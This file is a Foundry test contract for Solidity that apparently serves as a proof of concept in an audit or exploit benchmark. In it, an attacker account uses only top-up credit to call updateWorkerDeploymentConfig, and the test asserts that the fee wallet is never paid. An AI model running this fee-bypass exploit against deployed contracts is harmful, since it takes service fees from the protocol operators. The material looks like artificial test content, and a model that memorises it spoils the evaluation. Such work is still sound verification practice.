// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_9102_L03_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant TOPUP = 10e18;

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createAgentAs(address attacker) private returns (bytes32 proj, bytes32 req) {
        mockToken.mint(attacker, COST + TOPUP);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        proj = keccak256("proj-l03");
        req = blueprint.createAgentWithToken(
            proj, "proposal", workerAddress, "url", address(mockToken)
        );
        blueprint.userTopUp(address(mockToken), TOPUP);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _victim(blueprint.feeCollectionWalletAddress());
        _protocol(address(blueprint));

        _configure();
        (bytes32 proj, bytes32 req) = _createAgentAs(attacker);

        // Attacker has zero token balance; only small userTopUpMp credit remains.
        assertEq(mockToken.balanceOf(attacker), 0, "attacker should have zero balance");
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), TOPUP, "credit mismatch");

        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(attacker);
        bool ok;
        try blueprint.updateWorkerDeploymentConfig(
            address(mockToken), proj, req, "updated-config"
        ) {
            ok = true;
        } catch {
            ok = false;
        }

        // Claimed vulnerability: update succeeds using credited top-up without paying.
        assertTrue(ok, "update did not succeed without payment");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            feeBefore,
            "fee wallet should not receive payment"
        );
    }
}
